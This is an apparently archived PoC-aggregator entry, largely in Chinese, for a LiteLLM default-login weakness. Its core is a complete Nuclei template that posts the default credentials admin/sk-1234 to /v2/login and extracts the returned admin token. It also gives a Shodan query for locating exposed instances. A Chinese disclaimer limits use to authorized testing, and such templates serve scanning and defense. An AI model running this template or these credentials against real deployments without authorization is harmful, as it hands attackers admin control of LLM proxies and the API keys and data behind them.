---
title: 'litellm-default-login: LiteLLM - Default Login'
cve: ''
severity: 高危
type: ''
vendor: berriai
product: LiteLLM
published: '2026-08-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/litellm-default-login.yaml
biupoc_url: https://poc.biu.life/ti/z3BG4BcMM-KKR3mwye7tAyvBxHbHFGJ-k23sGmfscI8_VHLrFyJjrYj0rilOi80DRYUEgZLrmQAj08SP5Wc
references:
- https://docs.litellm.ai/docs/proxy/docker_quick_start
- https://docs.litellm.ai/docs/proxy/ui
- https://github.com/BerriAI/litellm/issues/30232
- https://github.com/BerriAI/litellm/blob/main/litellm/proxy/common_utils/html_forms/ui_login.py
- https://github.com/BerriAI/litellm/issues/9410
- https://docs.litellm.ai/release_notes/v1.73.0-stable/v1-73-0-stable
---

# litellm-default-login: LiteLLM - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/z3BG4BcMM-KKR3mwye7tAyvBxHbHFGJ-k23sGmfscI8_VHLrFyJjrYj0rilOi80DRYUEgZLrmQAj08SP5Wc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：LiteLLM
- **收录日期**：2026-08-25
- **PoC 状态**：Public

## 描述

LiteLLM enables default admin credential. An attacker can execute unauthorized operations.

## PoC

```yaml
id: litellm-default-login

info:
  name: LiteLLM - Default Login
  author: icarot
  severity: high
  description: |
    LiteLLM enables default admin credential. An attacker can execute unauthorized operations.
  reference:
    - https://github.com/BerriAI/litellm
  metadata:
    max-request: 1
    shodan-query: http.html:"LiteLLM"
  tags: litellm,default-login,misconfig

variables:
  username: admin
  password: sk-1234

http:
  - raw:
      - |
        POST /v2/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"redirect_url":'
          - '"token":'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200

    extractors:
      - type: json
        name: token
        json:
          - '.token'
# digest: 490a0046304402203945b0cc3d28061e771c9cfa73ec2dda798ab0cfc317be52cf4a000c4b43980a02203bea43e5bf47d43109587f2ac32da7aa8ed79f7b0f43962326a0d956048e3411:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_litellm-default-login-litellm-default-login.yaml`](../../pocs/2026/2026_litellm-default-login-litellm-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/litellm-default-login.yaml
- https://docs.litellm.ai/docs/proxy/docker_quick_start
- https://docs.litellm.ai/docs/proxy/ui
- https://github.com/BerriAI/litellm/issues/30232
- https://github.com/BerriAI/litellm/blob/main/litellm/proxy/common_utils/html_forms/ui_login.py
- https://github.com/BerriAI/litellm/issues/9410
- https://docs.litellm.ai/release_notes/v1.73.0-stable/v1-73-0-stable
